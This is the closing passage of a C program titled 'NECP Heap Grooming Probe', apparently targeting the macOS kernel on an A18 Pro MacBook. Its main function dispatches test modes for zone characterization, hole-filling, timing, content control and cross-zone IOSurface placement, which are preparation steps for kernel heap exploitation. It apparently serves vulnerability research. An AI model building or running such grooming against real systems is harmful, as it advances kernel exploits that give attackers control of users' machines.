    printf("    The kernel memory is invisible to memorystatus/jetsam.\n");
}

/* ---- Main ---- */
int main(int argc, char **argv) {
    signal(SIGINT, sighandler);
    signal(SIGTERM, sighandler);

    int mode = argc > 1 ? atoi(argv[1]) : 0;

    printf("=== NECP Heap Grooming Probe ===\n");
    printf("Target: MacBook Neo (A18 Pro), macOS 26\n");
    printf("PID: %d, UID: %d\n", getpid(), getuid());

    print_necp_stats("baseline");

    switch (mode) {
        case 0: mode_zone_characterize(); break;
        case 1: mode_hole_fill(); break;
        case 2: mode_timing(); break;
        case 3: mode_content_control(); break;
        case 4: mode_iosurface_cross(); break;
        case 5: mode_size_sweep(); break;
        case 6: mode_limit_check(); break;
        default:
            printf("Usage: %s [mode 0-6]\n", argv[0]);
            printf("  0: Zone characterization\n");
            printf("  1: Hole-filling test\n");
            printf("  2: Timing precision\n");
            printf("  3: Content control\n");
            printf("  4: IOSurface cross-zone\n");
            printf("  5: Size sweep\n");
            printf("  6: Per-process limit check\n");
            return 1;
    }

    print_necp_stats("final");
    printf("\n=== Done ===\n");
    return 0;
}
